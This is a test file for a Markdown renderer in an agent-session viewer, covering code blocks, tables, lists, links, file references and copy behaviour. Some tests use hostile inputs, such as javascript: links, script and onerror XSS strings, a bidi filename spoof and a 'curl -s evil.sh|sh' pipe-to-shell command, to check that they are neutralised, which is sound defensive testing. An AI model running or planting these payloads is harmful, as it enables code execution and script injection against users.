// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { ConvoColumn } from '../components/ConvoColumn';
import { fileKey, Markdown } from '../components/Markdown';
import { RightPanel } from '../components/RightPanel';
import { ReplayDataSource } from '../data/ReplayDataSource';
import { click, ev, jsonl, openSession, render } from './helpers';

async function md(text: string) {
  return render(<Markdown text={text} />);
}

describe('Markdown: the agent reply in the chat', () => {
  it('renders a fenced code block with its language and a Copy button, the code as written', async () => {
    const code = 'const a = 1;\nif (a < 2 && a > 0) {\n  console.log("<b>hi</b>");\n}';
    const r = await md(`Before\n\n\`\`\`ts\n${code}\n\`\`\`\n\nAfter`);
    const block = r.container.querySelector('.md-code')!;
    expect(block.querySelector('.md-lang')!.textContent).toBe('ts');
    expect(block.querySelector('pre > code')!.textContent).toBe(code);
    expect(block.querySelector('button[aria-label="Copy"]')).not.toBeNull();
    expect(block.querySelector('b')).toBeNull();
    expect(Array.from(r.container.querySelectorAll('p')).map((p) => p.textContent)).toEqual(['Before', 'After']);
    r.unmount();
  });

  it('a ```text block and an unclosed fence are code to their end', async () => {
    const r = await md('```text\n/Users/test/x\n**not bold**\n```\n\n~~~\nopen fence\n# not a heading');
    const codes = Array.from(r.container.querySelectorAll('pre > code')).map((c) => c.textContent);
    expect(codes).toEqual(['/Users/test/x\n**not bold**', 'open fence\n# not a heading']);
    expect(r.container.querySelector('strong, h1')).toBeNull();
    r.unmount();
  });

  it('renders inline code, and markup inside it stays text', async () => {
    const r = await md('See `/Users/test/.local/share/agentbus-mac/sessions/03e730ac3461128a` and ``a `tick` **b**``.');
    const codes = Array.from(r.container.querySelectorAll('p > code')).map((c) => c.textContent);
    expect(codes).toEqual(['/Users/test/.local/share/agentbus-mac/sessions/03e730ac3461128a', 'a `tick` **b**']);
    expect(r.container.querySelector('strong')).toBeNull();
    r.unmount();
  });

  it('ends a table before a list or quote containing a pipeline', async () => {
    for (const [marker, selector] of [['-', 'li'], ['2.', 'li'], ['>', 'blockquote']]) {
      const r = await md('| Status |\n| --- |\n| Ready |\n' + marker + ' Run `npm test | tee test.log`');
      expect(r.container.querySelectorAll('tbody tr')).toHaveLength(1);
      expect(r.container.querySelector(selector + ' code')?.textContent).toBe('npm test | tee test.log');
      r.unmount();
    }
  });

  it('keeps a row that only looks like a code block in its table', async () => {
    for (const row of ['```x``` | keep', '    ~~~ | keep']) {
      const r = await md('H | V\n--- | ---\n' + row + '\nnext | row');
      expect([...r.container.querySelectorAll('tbody td:last-child')].map((c) => c.textContent)).toEqual(['keep', 'row']);
      r.unmount();
    }
  });

  it('renders a GitHub table with its alignment, and a row short of cells is filled', async () => {
    const r = await md('| Name | Cost | Note |\n|:-----|-----:|:----:|\n| `a` | 1 | **x** |\n| b \\| c | 2 |\n\nafter');
    const table = r.container.querySelector('.md-table > table')!;
    expect(Array.from(table.querySelectorAll('th')).map((c) => c.textContent)).toEqual(['Name', 'Cost', 'Note']);
    const rows = Array.from(table.querySelectorAll('tbody tr')).map((tr) => Array.from(tr.querySelectorAll('td')).map((c) => c.textContent));
    expect(rows).toEqual([['a', '1', 'x'], ['b | c', '2', '']]);
    expect(table.querySelector('td code')!.textContent).toBe('a');
    expect(table.querySelector('td strong')!.textContent).toBe('x');
    const th = table.querySelectorAll('th') as NodeListOf<HTMLElement>;
    expect([th[0].style.textAlign, th[1].style.textAlign, th[2].style.textAlign]).toEqual(['left', 'right', 'center']);
    expect(r.container.querySelector('p')!.textContent).toBe('after');
    r.unmount();
  });

  it('a line with a pipe and no delimiter row is a paragraph', async () => {
    const r = await md('a | b\nc | d');
    expect(r.container.querySelector('table')).toBeNull();
    expect(r.container.querySelector('p')!.textContent).toBe('a | bc | d');
    r.unmount();
  });

  it('renders unordered, ordered and nested lists', async () => {
    const r = await md('Steps:\n\n1. one\n2. two\n   - inner a\n   - inner b\n3. three\n\n- x\n* y\n\n3. from three\n4. four');
    const ol = r.container.querySelectorAll(':scope > ol');
    expect(ol).toHaveLength(2);
    expect(Array.from(ol[0].querySelectorAll(':scope > li')).map((li) => li.firstChild!.textContent)).toEqual(['one', 'two', 'three']);
    expect(Array.from(ol[0].querySelectorAll('li > ul > li')).map((li) => li.textContent)).toEqual(['inner a', 'inner b']);
    expect(ol[1].getAttribute('start')).toBe('3');
    // A different bullet starts a new list.
    const ul = r.container.querySelectorAll(':scope > ul');
    expect(Array.from(ul).map((u) => u.textContent)).toEqual(['x', 'y']);
    r.unmount();
  });

  it('shows task-list status marks and leaves ordinary items alone', async () => {
    const r = await md('- [x] **Done**\n- [ ] Next\n  - [X] Nested\n- [x]\n- [ ]\n- [ ]\n  Continued\n- [label] Ordinary\n- \\[x] Literal');
    const marks = Array.from(r.container.querySelectorAll('.md-task-mark'));
    expect(marks.map((mark) => [mark.getAttribute('aria-label'), !!mark.querySelector('svg')])).toEqual([
      ['Completed task', true], ['Incomplete task', false], ['Completed task', true], ['Completed task', true],
      ['Incomplete task', false], ['Incomplete task', false],
    ]);
    expect(r.container.querySelector('li strong')?.textContent).toBe('Done');
    expect(r.container.textContent).toContain('[label] Ordinary');
    expect(r.container.textContent).toContain('[x] Literal');
    expect(r.container.textContent).toContain('Continued');
    r.unmount();
  });

  it('a year at the start of a line does not start a list inside a paragraph', async () => {
    const r = await md('It was\n2024. A good year.');
    expect(r.container.querySelector('ol')).toBeNull();
    r.unmount();
  });

  it('renders headings, a rule and a quote', async () => {
    const r = await md('# Title\n## Sub #\n###### Small\n#hashtag\n\n---\n\n> quoted **text**\n> more');
    expect(r.container.querySelector('h1')!.textContent).toBe('Title');
    expect(r.container.querySelector('h2')!.textContent).toBe('Sub');
    expect(r.container.querySelector('h6')!.textContent).toBe('Small');
    expect(r.container.querySelector('p')!.textContent).toBe('#hashtag');
    expect(r.container.querySelector('hr')).not.toBeNull();
    const q = r.container.querySelector('blockquote')!;
    expect(q.querySelector('strong')!.textContent).toBe('text');
    expect(q.innerHTML).toBe('<p>quoted <strong>text</strong><br>more</p>');
    r.unmount();
  });

  it('renders bold, italics and strikethrough; snake_case and lone stars stay text', async () => {
    const r = await md('**bold** and __also__, *it* and _it2_, ***both***, ~~gone~~, my_var_name, 2 * 3 * 4');
    const p = r.container.querySelector('p')!;
    expect(Array.from(p.querySelectorAll(':scope > strong')).map((e) => e.textContent)).toEqual(['bold', 'also', 'both']);
    expect(Array.from(p.querySelectorAll(':scope > em')).map((e) => e.textContent)).toEqual(['it', 'it2']);
    expect(p.querySelector('strong > em')!.textContent).toBe('both');
    expect(p.querySelector('del')!.textContent).toBe('gone');
    expect(p.textContent).toContain('my_var_name, 2 * 3 * 4');
    r.unmount();
  });

  it('italics may hold bold: the second mark of "**" never closes the italics', async () => {
    const r = await md('*see **this** now* and *a\\** too');
    const p = r.container.querySelector('p')!;
    const em = p.querySelector(':scope > em')!;
    expect(em.textContent).toBe('see this now');
    expect(em.querySelector('strong')!.textContent).toBe('this');
    // An escaped mark before the closing one still closes.
    expect(Array.from(p.querySelectorAll(':scope > em')).map((e) => e.textContent)).toEqual(['see this now', 'a*']);
    r.unmount();
  });

  it('a quote ends at a list item, a heading or a fence that has no ">"', async () => {
    const r = await md('> note\n- item\n\n> quoted\n# Title\n\n> lazy\ncontinues');
    const qs = r.container.querySelectorAll('blockquote');
    expect(Array.from(qs).map((q) => q.innerHTML)).toEqual(['<p>note</p>', '<p>quoted</p>', '<p>lazy<br>continues</p>']);
    expect(r.container.querySelector('ul > li')!.textContent).toBe('item');
    expect(r.container.querySelector('blockquote ul')).toBeNull();
    expect(r.container.querySelector('h1')!.textContent).toBe('Title');
    r.unmount();
  });

  // 300 levels: ten times the nesting cap and three times the most the test
  // allows, so a parse without the cap fails it the same way thousands did.
  it('nesting far past the cap, in quotes or lists, renders, the deepest as text', async () => {
    const r = await md('>'.repeat(300) + ' deep\n\n' + Array.from({ length: 300 }, (_, n) => `${'  '.repeat(n)}- x`).join('\n'));
    let q = r.container.querySelector('blockquote');
    let levels = 0;
    while (q) {
      levels++;
      q = q.querySelector(':scope > blockquote');
    }
    expect(levels).toBeGreaterThan(10);
    expect(levels).toBeLessThan(100);
    expect(r.container.textContent).toContain('deep');
    expect(r.container.querySelectorAll('li').length).toBeLessThan(100);
    r.unmount();
  });

  it('a web link opens in a new tab with noreferrer noopener', async () => {
    const r = await md('Read [the **docs**](https://example.com/a_(b) "t"), <http://x.org/y> or https://e.com/p?q=1.');
    const links = Array.from(r.container.querySelectorAll('a'));
    expect(links.map((a) => a.getAttribute('href'))).toEqual(['https://example.com/a_(b)', 'http://x.org/y', 'https://e.com/p?q=1']);
    expect(links.map((a) => a.textContent)).toEqual(['the docs', 'http://x.org/y', 'https://e.com/p?q=1']);
    for (const a of links) {
      expect(a.getAttribute('target')).toBe('_blank');
      expect(a.getAttribute('rel')).toBe('noreferrer noopener');
    }
    expect(r.container.querySelector('p')!.textContent!.endsWith('https://e.com/p?q=1.')).toBe(true);
    r.unmount();
  });

  it('a javascript:, data: or mailto: link is not a link, and shows as written', async () => {
    const src = '[a](javascript:alert(1)) [b](JavaScript:alert(2)) [c](data:text/html,x) [m](mailto:x@e.com) <javascript:x>';
    const r = await md(src);
    expect(r.container.querySelector('a')).toBeNull();
    expect(r.container.textContent).toBe(src);
    r.unmount();
  });

  it('a link to a local file is a file reference, never a browser link: its words, the path from the session folder with its line, the full path on hover', async () => {
    const full = '/Users/test/.local/share/agentbus-mac/sessions/14b92fbf510e8dce/cmd/agentbus/main.go:69';
    const r = await render(
      <Markdown
        text={`See [current CLI source](${full}) and [a.ts](/home/me/proj/src/a.ts#L12) and [./file](./file) and [x](file:///tmp/x%20y.txt).`}
        files={{ session: '14b92fbf510e8dce', folder: '/home/me/proj/' }}
      />,
    );
    expect(r.container.querySelector('a')).toBeNull();
    const refs = Array.from(r.container.querySelectorAll('.md-file'));
    expect(refs.map((f) => f.textContent)).toEqual([
      'current CLI source cmd/agentbus/main.go:69',
      'a.ts src/a.ts:12',
      './file',
      'x /tmp/x y.txt',
    ]);
    expect(refs.map((f) => f.getAttribute('title'))).toEqual([full, '/home/me/proj/src/a.ts:12', './file', '/tmp/x y.txt']);
    expect(refs[0].querySelector('.md-file-path')!.textContent).toBe('cmd/agentbus/main.go:69');
    r.unmount();
  });

  it('a file link outside the session folder keeps its whole path; without a session the path shows as written', async () => {
    const r = await md('[other](/Users/test/.local/share/agentbus-mac/sessions/aaaaaaaaaaaaaaaa/x.go) [main.go:3](main.go:3)');
    const refs = Array.from(r.container.querySelectorAll('.md-file'));
    expect(refs.map((f) => f.textContent)).toEqual(['other /Users/test/.local/share/agentbus-mac/sessions/aaaaaaaaaaaaaaaa/x.go', 'main.go:3']);
    expect(r.container.querySelector('a')).toBeNull();
    r.unmount();
  });

  it('a file path keeps its line on screen and drops it when matched to a change', () => {
    const base = { session: '14b92fbf510e8dce', folder: '/home/me/proj' };
    expect(fileKey('/home/me/proj/src/a.ts:12', base)).toBe('src/a.ts');
    expect(fileKey('/home/me/proj/src/a.ts#L12', base)).toBe('src/a.ts');
    expect(fileKey('./src/a.ts', base)).toBe('src/a.ts');
    expect(fileKey('src/a.ts', base)).toBe('src/a.ts');
    expect(fileKey('/home/me/proj/src/a.ts:12', base)).toBe(fileKey('src/a.ts', base));
    // A longer name, or the same name in another directory, is a different file.
    expect(fileKey('/home/me/proj/src/a.ts', base)).not.toBe(fileKey('/home/me/proj/a.ts', base));
    expect(fileKey('/home/me/proj/lib/a.txt', base)).not.toBe(fileKey('/home/me/proj/a.txt', base));
    expect(fileKey('/home/me/proj/xa.txt', base)).not.toBe('a.txt');
    const full = '/Users/test/.local/share/agentbus-mac/sessions/14b92fbf510e8dce/cmd/agentbus/main.go:69';
    expect(fileKey(full, base)).toBe('cmd/agentbus/main.go');
    expect(fileKey('cmd/agentbus/main.go', base)).toBe('cmd/agentbus/main.go');
    const copy = '/data/agentbus-runner/work/copies/ws_0123456789abcdef/src/a.ts:3';
    expect(fileKey(copy, { ...base, workspace: 'ws_0123456789abcdef' })).toBe('src/a.ts');
  });

  it('a click on a local file copies its full path, line included, and does not select the turn under it', async () => {
    let picks = 0;
    let copied = '';
    const own = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: { writeText: (t: string) => { copied = t; } }, configurable: true });
    try {
      const r = await render(
        <div onClick={() => { picks++; }}>
          <Markdown text={'See [current CLI source](/Users/you/project/cmd/agentbus/main.go:6) and [web](https://example.com/a) and [no line](./readme.md)'} />
        </div>,
      );
      const files = Array.from(r.container.querySelectorAll('.md-file'));
      expect(files.map((f) => f.tagName)).toEqual(['BUTTON', 'BUTTON']);
      expect(files[0].textContent).toBe('current CLI source /Users/you/project/cmd/agentbus/main.go:6');
      expect(files[0].getAttribute('title')).toBe('/Users/you/project/cmd/agentbus/main.go:6');
      expect(files[1].textContent).toBe('no line ./readme.md');
      await click(files[0]);
      expect(copied).toBe('/Users/you/project/cmd/agentbus/main.go:6');
      expect(picks).toBe(0);
      await click(files[1]);
      expect(copied).toBe('./readme.md');
      expect(picks).toBe(0);
      const web = r.container.querySelector('a')!;
      expect(web.getAttribute('href')).toBe('https://example.com/a');
      expect(web.getAttribute('target')).toBe('_blank');
      await click(web);
      expect(picks).toBe(0);
      expect(r.container.querySelectorAll('a')).toHaveLength(1);
      await click(r.container.querySelector('p'));
      expect(picks).toBe(1);
      r.unmount();
    } finally {
      if (own) Object.defineProperty(navigator, 'clipboard', own);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('a copied path holds no control or format character, and the link says Copied', async () => {
    let copied = '';
    const own = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: { writeText: (t: string) => { copied = t; } }, configurable: true });
    try {
      const r = await md('[docs](curl%20-s%20evil.sh%7Csh%0A) [more](a%0D%0Ab%1B%7F%C2%85%E2%80%A8%E2%80%A9.ts) [bidi](a%E2%80%AEst.%E2%80%8Bexe%EF%BB%BF) [none](%0A)');
      const files = r.container.querySelectorAll('.md-file');
      expect(files).toHaveLength(3);
      expect(r.container.querySelector('[role="status"]')).toBeNull();
      await click(files[0]);
      expect(copied).toBe('curl -s evil.sh|sh');
      expect(files[0].nextElementSibling!.textContent).toBe(' Copied');
      await click(files[1]);
      expect(copied).toBe('ab.ts');
      await click(files[2]);
      expect(copied).toBe('ast.exe');
      expect(files[2].textContent).toBe('bidi ast.exe');
      // A cockpit link, like every other.
      expect(Array.from(files).every((f) => f.classList.contains('lnk'))).toBe(true);
      r.unmount();
    } finally {
      if (own) Object.defineProperty(navigator, 'clipboard', own);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('a file click with a handler reports the path and does not also copy it', async () => {
    let copied = '';
    let got = '';
    const own = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: { writeText: (t: string) => { copied = t; } }, configurable: true });
    try {
      const r = await render(
        <Markdown text={'[main.go:3](main.go:3)'} onFile={(file) => { got = file.full; }} />,
      );
      await click(r.container.querySelector('.md-file'));
      expect(got).toBe('main.go:3');
      expect(copied).toBe('');
      expect(r.container.querySelector('.md-file')!.textContent).toBe('main.go:3');
      r.unmount();
    } finally {
      if (own) Object.defineProperty(navigator, 'clipboard', own);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('a javascript: or data: link is not a file button', async () => {
    const r = await md('[a](javascript:alert(1)) [c](data:text/html,x)');
    expect(r.container.querySelector('a, .md-file, button')).toBeNull();
    r.unmount();
  });

  it('a link into the session\'s copy, a folder named by its workspace, shows the path from the copy', async () => {
    const at = (dir: string) => `/Users/test/.local/share/${dir}/ws_0123456789abcdef/cmd/main.go:69`;
    const dirs = ['agentbus-runner/work/copies', 'agentbus-copies', 'agentbus-mac-copies', 'agentbus/sessions'];
    const r = await render(
      <Markdown
        text={dirs.map((d) => `[main](${at(d)})`).join(' ')}
        files={{ session: '14b92fbf510e8dce', workspace: 'ws_0123456789abcdef', folder: '/home/me/proj' }}
      />,
    );
    const refs = Array.from(r.container.querySelectorAll('.md-file'));
    expect(refs.map((f) => f.textContent)).toEqual(dirs.map(() => 'main cmd/main.go:69'));
    expect(refs.map((f) => f.getAttribute('title'))).toEqual(dirs.map(at));
    r.unmount();
  });

  it('a link into another workspace\'s copy, or a folder kept beside the copies, keeps its whole path', async () => {
    const paths = [
      '/data/agentbus-runner/work/copies/ws_fedcba9876543210/main.go',
      '/data/agentbus-runner/work/copies/.temps/ws_0123456789abcdef/s_a/main.go',
      '/home/me/ws_0123456789abcdef/main.go',
    ];
    const r = await render(
      <Markdown text={paths.map((p) => `[x](${p})`).join(' ')} files={{ session: 's1', workspace: 'ws_0123456789abcdef' }} />,
    );
    const refs = Array.from(r.container.querySelectorAll('.md-file'));
    expect(refs.map((f) => f.textContent)).toEqual(paths.map((p) => `x ${p}`));
    r.unmount();
  });

  it('the chat, the Result tab and a model call all show a file link from the session\'s copy', async () => {
    const full = '/data/agentbus-runner/work/copies/ws_0123456789abcdef/src/a.ts:3';
    const text = `See [the fix](${full}).`;
    const src = new ReplayDataSource(
      jsonl([
        ev({ kind: 'turn.started', session: 's1', exchange: 'x1', text: 'fix it' }),
        ev({ kind: 'model.requested', session: 's1', exchange: 'x1', model: 'm' }),
        ev({ kind: 'model.responded', session: 's1', exchange: 'x1', status: 200, stop_reason: 'end_turn', text }),
        ev({ kind: 'turn.completed', session: 's1', exchange: 'x1', text }),
      ]),
    );
    const session = { ...(await openSession(src, 's1'))!, workspace: 'ws_0123456789abcdef' };
    const turn = session.turnsList[0];
    const panel = { turn, session, totalTurns: 1, selection: null, onSelectEvent: () => {} };
    const views = [
      <ConvoColumn session={session} selectedTurn={null} onSelectTurn={() => {}} />,
      <RightPanel {...panel} />,
      <RightPanel {...panel} level="call" callId={turn.detail!.modelCalls[0].requested.id} />,
    ];
    for (const view of views) {
      const r = await render(view);
      // A model call opens on what was sent; its reply is the Reply tab.
      const reply = Array.from(r.container.querySelectorAll('.tab')).find((t) => t.textContent === 'Reply');
      if (reply) await click(reply);
      const ref = r.container.querySelector('.md-file')!;
      expect(ref.textContent).toBe('the fix src/a.ts:3');
      expect(ref.getAttribute('title')).toBe(full);
      r.unmount();
    }
  });

  it('a backslash escape in a web link address is dropped, and an escaped parenthesis need not balance', async () => {
    const r = await md(
      '[wiki](https://en.wikipedia.org/wiki/Foo_\\(bar\\)) [open](https://e.com/a\\(b) [close](https://e.com/a\\)b) [angle](<https://e.com/a\\(b\\)>)',
    );
    const links = Array.from(r.container.querySelectorAll('a'));
    expect(links.map((a) => a.getAttribute('href'))).toEqual([
      'https://en.wikipedia.org/wiki/Foo_(bar)',
      'https://e.com/a(b',
      'https://e.com/a)b',
      'https://e.com/a(b)',
    ]);
    expect(r.container.textContent).toBe('wiki open close angle');
    r.unmount();
  });

  it('a file link drops the escapes of a parenthesis pair, and keeps the backslashes of a Windows path', async () => {
    const r = await md(
      '[page](src/app/\\(shop\\)/page.tsx) [angle](<src/app/\\(shop\\)/page.tsx>) [win](src\\app\\page.tsx) [hidden](src\\.hidden\\a.ts) [group](src\\app\\(shop)\\page.tsx)',
    );
    const refs = Array.from(r.container.querySelectorAll('.md-file'));
    expect(refs.map((f) => f.getAttribute('title'))).toEqual([
      'src/app/(shop)/page.tsx',
      'src/app/(shop)/page.tsx',
      'src\\app\\page.tsx',
      'src\\.hidden\\a.ts',
      'src\\app\\(shop)\\page.tsx',
    ]);
    r.unmount();
  });

  it('a file link whose label is its own path shows the path once, escaped or not', async () => {
    for (const [src, shown] of [
      ['[src/app/\\(shop\\)/page.tsx](src/app/\\(shop\\)/page.tsx)', 'src/app/(shop)/page.tsx'],
      ['[src/app/\\(shop\\)/page.tsx](<src/app/\\(shop\\)/page.tsx>)', 'src/app/(shop)/page.tsx'],
      ['[src\\.hidden\\a.ts](src\\.hidden\\a.ts)', 'src\\.hidden\\a.ts'],
    ]) {
      const r = await md(src);
      expect(r.container.textContent).toBe(shown);
      r.unmount();
    }
  });

  it('an address that is neither web nor local stays text when its punctuation is escaped', async () => {
    const r = await md('[a](javascript\\:alert) [b](data\\:text/html,x) [c](\\/\\/evil.com)');
    expect(r.container.querySelectorAll('a, .md-file')).toHaveLength(0);
    r.unmount();
  });

  it('a link inside a link text is not nested', async () => {
    const r = await md('[https://a.com](https://b.com)');
    const links = r.container.querySelectorAll('a');
    expect(links).toHaveLength(1);
    expect(links[0].getAttribute('href')).toBe('https://b.com/');
    r.unmount();
  });

  it('a <script> or other HTML tag shows as text and is never made an element', async () => {
    const src = '<script>alert(1)</script>\n<img src=x onerror=alert(1)>\n<b>bold?</b> &amp;';
    const r = await md(src);
    expect(r.container.querySelector('script, img, b')).toBeNull();
    expect(r.container.textContent).toBe(src.replace(/\n/g, ''));
    // Inside a table cell and a heading too.
    const r2 = await md('# <i>x</i>\n\n| <script>y</script> |\n| - |\n| <img src=z> |');
    expect(r2.container.querySelector('script, img, i')).toBeNull();
    expect(r2.container.querySelector('h1')!.textContent).toBe('<i>x</i>');
    expect(r2.container.querySelector('th')!.textContent).toBe('<script>y</script>');
    r.unmount();
    r2.unmount();
  });

  it('a fence keeps its tabs, in what it shows and what Copy writes, and a fence may start with a tab', async () => {
    const r = await md('```makefile\nall:\n\tgo test ./...\n```\n\n\t```go\n\tfunc f() {\n\t\treturn\n\t}\n\t```\n\n- item\n\n  ```\n  \tx\n  ```');
    const codes = Array.from(r.container.querySelectorAll('pre > code')).map((c) => c.textContent);
    expect(codes).toEqual(['all:\n\tgo test ./...', 'func f() {\n\treturn\n}', '\tx']);
    expect(r.container.querySelectorAll('.md-lang')[1].textContent).toBe('go');
    let copied = '';
    // The clipboard is put back as it was, so no later test sees this one.
    const own = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: { writeText: (t: string) => { copied = t; } }, configurable: true });
    try {
      await click(r.container.querySelector('.md-code button[aria-label="Copy"]'));
    } finally {
      if (own) Object.defineProperty(navigator, 'clipboard', own);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
    expect(copied).toBe('all:\n\tgo test ./...');
    expect(Object.getOwnPropertyDescriptor(navigator, 'clipboard')).toEqual(own);
    r.unmount();
  });

  it('a cut preview ends in a mark that is never part of a link or a fence', async () => {
    const r = await render(<Markdown text={'See https://example.com/foo'} cut />);
    expect(r.container.querySelector('a')!.getAttribute('href')).toBe('https://example.com/foo');
    expect(r.container.querySelector('p')!.textContent).toBe('See https://example.com/foo…');
    const r2 = await render(<Markdown text={'```\ncode\n```'} cut />);
    expect(r2.container.querySelector('pre > code')!.textContent).toBe('code');
    expect(r2.container.querySelector('.md-cut')!.textContent).toBe('…');
    const r3 = await render(<Markdown text={'- a\n- b'} cut />);
    expect(Array.from(r3.container.querySelectorAll('li')).map((li) => li.textContent)).toEqual(['a', 'b…']);
    r.unmount();
    r2.unmount();
    r3.unmount();
  });

  it('a bare url leaves out a "]" or ")" it did not open, and a trailing ellipsis', async () => {
    const r = await md('[https://example.com/docs] (see https://e.com/a_(b)) https://x.org/y…');
    expect(Array.from(r.container.querySelectorAll('a')).map((a) => a.getAttribute('href'))).toEqual([
      'https://example.com/docs',
      'https://e.com/a_(b)',
      'https://x.org/y',
    ]);
    expect(r.container.textContent).toBe('[https://example.com/docs] (see https://e.com/a_(b)) https://x.org/y…');
    r.unmount();
  });

  it('a bare url leaves out the sentence marks of other scripts at its end, and a "）" it did not open', async () => {
    for (const mark of ['።', '፡፡', '፣', '،', '؟', '۔', '।', '。', '，', '！', '？', '）。']) {
      const r = await md(`（https://example.com/docs${mark} https://example.com/a${mark}\nnext`);
      expect(Array.from(r.container.querySelectorAll('a')).map((a) => a.getAttribute('href'))).toEqual([
        'https://example.com/docs',
        'https://example.com/a',
      ]);
      expect(r.container.textContent).toBe(`（https://example.com/docs${mark} https://example.com/a${mark}next`);
      r.unmount();
    }
  });

  it('a bare url keeps such a mark inside it', async () => {
    for (const url of [
      'https://ja.wikipedia.org/wiki/モーニング娘。の楽曲一覧',
      'https://zh.wikipedia.org/wiki/你好，李焕英',
      'https://example.com/a?q=何？&x=1',
      'https://example.com/東京（駅）',
    ]) {
      const r = await md(`${url}。`);
      expect(r.container.querySelector('a')?.textContent).toBe(url);
      expect(r.container.textContent).toBe(`${url}。`);
      r.unmount();
    }
  });

  it('a single newline is a line break, a blank line a new paragraph, and escapes keep marks', async () => {
    const r = await md('one\ntwo\n\nthree \\*not\\* em');
    const ps = r.container.querySelectorAll('p');
    expect(ps).toHaveLength(2);
    expect(ps[0].querySelectorAll('br')).toHaveLength(1);
    expect(ps[0].innerHTML).toBe('one<br>two');
    expect(ps[1].textContent).toBe('three *not* em');
    expect(r.container.querySelector('em')).toBeNull();
    r.unmount();
  });

  it('a block at the top takes its direction from its own text, what is inside it follows, and code stays left to right', async () => {
    const r = await md(
      '# عنوان\n\nشغّل `git push` الآن\n\nEnglish text\n\n- أول\n\n  ```sh\n  npm test\n  ```\n\n> اقتباس\n\n| الملف |\n| --- |\n| `a.py` |\n\n[الملف](/Users/test/a.txt)',
    );
    for (const block of ['h1', 'p', 'ul', 'blockquote', '.md-table']) expect(r.container.querySelector(block)!.getAttribute('dir')).toBe('auto');
    // dir="auto" does not look inside an element that has its own dir, so a
    // paragraph in a quote or a list has none.
    expect(r.container.querySelectorAll('blockquote [dir="auto"], ul [dir="auto"], .md-table [dir="auto"]')).toHaveLength(0);
    const inline = Array.from(r.container.querySelectorAll(':not(pre) > code'));
    expect(inline.map((c) => c.textContent)).toEqual(['git push', 'a.py', '/Users/test/a.txt']);
    expect(inline.every((c) => c.getAttribute('dir') === 'ltr')).toBe(true);
    expect(r.container.querySelector('ul .md-code')!.getAttribute('dir')).toBe('ltr');
    r.unmount();
  });
});

describe('Markdown in the chat and raw in the turn panel', () => {
  const reply = '**Done.** Files:\n\n```text\n/Users/test/a.txt\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |';
  async function session() {
    const src = new ReplayDataSource(
      jsonl([
        ev({ kind: 'turn.started', session: 'm1', turn: 'T1', exchange: 'x1', text: 'list **files** `x`' }),
        ev({ kind: 'model.requested', session: 'm1', turn: 'T1', exchange: 'x1', model: 'm' }),
        ev({ kind: 'model.responded', session: 'm1', turn: 'T1', exchange: 'x1', status: 200, text: reply }),
      ]),
    );
    return (await openSession(src, 'm1'))!;
  }

  it('the chat formats the agent reply and leaves the person message as typed', async () => {
    const s = await session();
    const r = await render(<ConvoColumn session={s} selectedTurn={null} onSelectTurn={() => {}} />);
    const agent = r.container.querySelector('#convo .m-agent')!;
    expect(agent.querySelector('strong')!.textContent).toBe('Done.');
    expect(agent.querySelector('pre > code')!.textContent).toBe('/Users/test/a.txt');
    expect(agent.querySelector('table')).not.toBeNull();
    const bubble = r.container.querySelector('#convo .m-user .bubble')!;
    expect(bubble.textContent).toBe('list **files** `x`');
    expect(bubble.querySelector('strong, code')).toBeNull();
    r.unmount();
  });

  it('the Result tab and a call reply report a file click for that turn', async () => {
    const reply = 'See [main](/work/main.go:4)';
    const src = new ReplayDataSource(
      jsonl([
        ev({ kind: 'turn.started', session: 'm1', turn: 'T1', exchange: 'x1', folder: '/work', text: 'look' }),
        ev({ kind: 'model.requested', session: 'm1', turn: 'T1', exchange: 'x1', model: 'm' }),
        ev({ kind: 'model.responded', session: 'm1', turn: 'T1', exchange: 'x1', status: 200, text: reply }),
      ]),
    );
    const s = (await openSession(src, 'm1'))!;
    const turn = s.turnsList[0];
    const got: { id: string; folder?: string; full: string }[] = [];
    const onOpenFile = (t: { id: string; folder?: string }, _base: { folder?: string }, file: { full: string }) => {
      got.push({ id: t.id, folder: t.folder, full: file.full });
    };
    const result = await render(<RightPanel turn={turn} totalTurns={1} selection={null} onSelectEvent={() => {}} onOpenFile={onOpenFile} />);
    await click(result.container.querySelector('#d-body .md-file'));
    expect(got).toEqual([{ id: turn.id, folder: '/work', full: '/work/main.go:4' }]);
    expect(result.container.querySelector('.md-file')!.getAttribute('title')).toBe('/work/main.go:4');
    result.unmount();

    const call = await render(
      <RightPanel
        level="call"
        callId={turn.detail!.modelCalls[0].requested.id}
        turn={turn}
        totalTurns={1}
        session={s}
        onOpenFile={onOpenFile}
      />,
    );
    await click(Array.from(call.container.querySelectorAll('#d-tabs .tab')).find((t) => t.textContent === 'Reply'));
    await click(call.container.querySelector('#d-body .md-file'));
    expect(got[1]).toEqual({ id: turn.id, folder: '/work', full: '/work/main.go:4' });
    call.unmount();
  });

  it('the person message and the message box take their direction from their text', async () => {
    const s = await session();
    const r = await render(<ConvoColumn session={s} selectedTurn={null} onSelectTurn={() => {}} onSend={async () => undefined} />);
    expect(r.container.querySelector('#convo .m-user .bubble')!.getAttribute('dir')).toBe('auto');
    expect(r.container.querySelector('textarea#input')!.getAttribute('dir')).toBe('auto');
    r.unmount();
  });

  it('the turn panel\'s Result tab formats the reply as the chat does', async () => {
    const s = await session();
    const turn = s.turnsList[0];
    const r = await render(<RightPanel turn={turn} totalTurns={1} selection={null} onSelectEvent={() => {}} />);
    const result = r.container.querySelector('#d-body .md-reply')!;
    expect(result.querySelector('strong')!.textContent).toBe('Done.');
    expect(result.querySelector('pre > code')!.textContent).toBe('/Users/test/a.txt');
    expect(result.querySelector('table')).not.toBeNull();
    expect(result.textContent).not.toContain('**Done.**');
    expect(result.textContent).not.toContain('```');
    r.unmount();
  });
});
